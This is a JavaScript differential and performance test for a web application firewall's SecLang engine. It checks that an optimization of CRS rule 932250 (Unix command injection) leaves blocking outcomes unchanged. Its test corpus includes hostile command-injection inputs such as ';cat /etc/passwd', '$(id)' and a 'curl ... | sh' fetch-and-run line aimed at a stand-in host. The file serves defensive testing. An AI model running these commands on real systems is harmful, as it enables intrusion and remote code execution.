import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { performance } from "node:perf_hooks";
import { resolve } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";

const root = resolve(fileURLToPath(new URL("../", import.meta.url)));
const { compileSecLang, executeSecLang } = await import(
  pathToFileURL(resolve(root, "scr/seclang/index.js"))
);
const { createPCRE2Backend } = await import(
  pathToFileURL(resolve(root, "scr/seclang/pcre2.js"))
);
const { createInjectionDetectors } = await import(
  pathToFileURL(resolve(root, "scr/seclang/libinjection.js"))
);
const { createRequiredLiteralMatcher } = await import(
  pathToFileURL(resolve(root, "scr/seclang/literal-search.js"))
);

const bundle = JSON.parse(await readFile(resolve(root, "rules/seclang-bundle.json"), "utf8"));
const targetStatement = bundle.ast.find((statement) =>
  statement.args?.[2]?.includes("id:932250,"),
);
assert.ok(targetStatement, "upstream CRS Rule 932250 must remain available for the performance comparison");
const targetPattern = targetStatement.args[1].slice(4);
const [pcre2Module, injectionModule] = await Promise.all([
  readFile(resolve(root, "scr/seclang/vendor/pcre2.wasm")).then(WebAssembly.compile),
  readFile(resolve(root, "scr/seclang/vendor/libinjection.wasm")).then(WebAssembly.compile),
]);

function instrumentBackend(native, counters) {
  return {
    reset() {
      native.reset?.();
    },
    compile(pattern, options) {
      const regex = native.compile(pattern, options);
      return {
        groupCount: () => regex.groupCount(),
        test(value) {
          if (pattern === targetPattern) counters.targetPcreCalls++;
          return regex.test(value);
        },
        matcher(value) {
          return regex.matcher(value);
        },
        destroy() {
          regex.destroy?.();
        },
      };
    },
  };
}

function collectFastRegexes(program) {
  const fastRegexes = [];
  for (const rootRule of program.instructions) {
    for (let step = rootRule; step?.type === "rule"; step = step.next) {
      if (step.operator?.fastRegex) fastRegexes.push(step.operator.fastRegex);
      for (const selector of step.selectors ?? [])
        if (selector.keyFastRegex) fastRegexes.push(selector.keyFastRegex);
    }
  }
  return fastRegexes;
}

async function createProgram(useAlternatives) {
  const counters = { targetPcreCalls: 0 };
  const regexBackend = instrumentBackend(await createPCRE2Backend(pcre2Module), counters);
  const program = compileSecLang(bundle.source, {
    strict: true,
    files: bundle.files,
    precompiledStatements: bundle.ast,
    regexBackend,
    detectors: await createInjectionDetectors(injectionModule),
  });
  if (!useAlternatives) {
    const fastRegexes = collectFastRegexes(program);
    for (const fastRegex of fastRegexes) {
      fastRegex.requiredLiteralAlternatives = undefined;
      fastRegex.requiredLiteralAlternativeIds = undefined;
    }
    program.requiredLiteralMatcher = createRequiredLiteralMatcher(fastRegexes);
  }
  return { program, counters };
}

function requestFor(value) {
  const bodyText = JSON.stringify({ payload: value });
  return {
    url: "https://api.test/inventory",
    method: "POST",
    headers: new Headers({ host: "api.test", "content-type": "application/json" }),
    bodyText: "",
    bodyBytes: new TextEncoder().encode(bodyText),
    protocol: "HTTP/1.1",
    remoteAddr: "192.0.2.4",
  };
}

function inspect(state, value) {
  const before = state.counters.targetPcreCalls;
  const result = executeSecLang(state.program, requestFor(value), {
    requestBodyAccess: true,
    captureDiagnostics: true,
  });
  return {
    outcome: {
      blocked: result.blocked,
      status: result.status,
      matched: result.matched,
      score: result.score,
    },
    targetPcreCalls: state.counters.targetPcreCalls - before,
  };
}

function deterministicCorpus() {
  const values = [
    "ordinary catalog text",
    "bash -c id",
    ";cat /etc/passwd",
    "$(id)",
    "curl https://example.test/x | sh",
    "whoami",
    "busybox",
    "strace -p 1",
    "b\\u\\s\\y\\b\\o\\x",
    "plain text with punctuation: , . ; : () [] {}",
    "application/json; charset=utf-8",
    "x".repeat(1024),
    " ".repeat(1024),
  ];
  let seed = 0x932250;
  for (let sample = 0; sample < 96; sample++) {
    let value = "";
    const length = (sample * 37) % 129;
    for (let index = 0; index < length; index++) {
      seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0;
      value += String.fromCharCode(32 + (seed % 95));
    }
    values.push(value);
  }
  return values;
}

const withAlternatives = await createProgram(true);
const withoutAlternatives = await createProgram(false);
const corpus = deterministicCorpus();
for (const value of corpus) {
  const optimized = inspect(withAlternatives, value);
  const baseline = inspect(withoutAlternatives, value);
  assert.deepEqual(
    optimized.outcome,
    baseline.outcome,
    `required-literal alternatives changed the full CRS result for ${JSON.stringify(value.slice(0, 128))}`,
  );
}

const largeBenign = `ordinary catalog text ${"a".repeat(65_536)}`;
const largeRequest = requestFor(largeBenign);
for (let warmup = 0; warmup < 3; warmup++) {
  executeSecLang(withAlternatives.program, largeRequest, { requestBodyAccess: true, captureDiagnostics: false });
  executeSecLang(withoutAlternatives.program, largeRequest, { requestBodyAccess: true, captureDiagnostics: false });
}
const optimizedSamples = [];
const baselineSamples = [];
let optimizedTargetPcreCalls = 0;
let baselineTargetPcreCalls = 0;
for (let sample = 0; sample < 11; sample++) {
  const order = sample % 2 === 0
    ? [[withAlternatives, optimizedSamples], [withoutAlternatives, baselineSamples]]
    : [[withoutAlternatives, baselineSamples], [withAlternatives, optimizedSamples]];
  for (const [state, samples] of order) {
    const before = state.counters.targetPcreCalls;
    const start = performance.now();
    const result = executeSecLang(state.program, largeRequest, {
      requestBodyAccess: true,
      captureDiagnostics: false,
    });
    const elapsedMs = performance.now() - start;
    samples.push({ wallMs: elapsedMs });
    const calls = state.counters.targetPcreCalls - before;
    if (state === withAlternatives) optimizedTargetPcreCalls += calls;
    else baselineTargetPcreCalls += calls;
    assert.equal(result.blocked, false, "large ordinary JSON input must remain allowed");
  }
}

function summary(samples) {
  const wall = samples.map((sample) => sample.wallMs).sort((left, right) => left - right);
  return {
    medianMs: +wall[Math.floor(wall.length / 2)].toFixed(3),
    p95Ms: +wall[Math.ceil(wall.length * 0.95) - 1].toFixed(3),
  };
}

assert.equal(optimizedTargetPcreCalls, 0, "large ordinary input should skip the costly CRS PCRE2 call");
assert.ok(baselineTargetPcreCalls > 0, "the comparison path must exercise the costly CRS PCRE2 call");
console.log(JSON.stringify({
  upstream: bundle.upstreams?.[0]?.ref,
  rule: "932250",
  differentialInputs: corpus.length,
  fullCrsOutcomesEqual: true,
  largeBenignUtf8Bytes: new TextEncoder().encode(JSON.stringify({ payload: largeBenign })).length,
  optimized: { ...summary(optimizedSamples), targetPcreCalls: optimizedTargetPcreCalls },
  baseline: { ...summary(baselineSamples), targetPcreCalls: baselineTargetPcreCalls },
}));

withAlternatives.program.dispose();
withoutAlternatives.program.dispose();
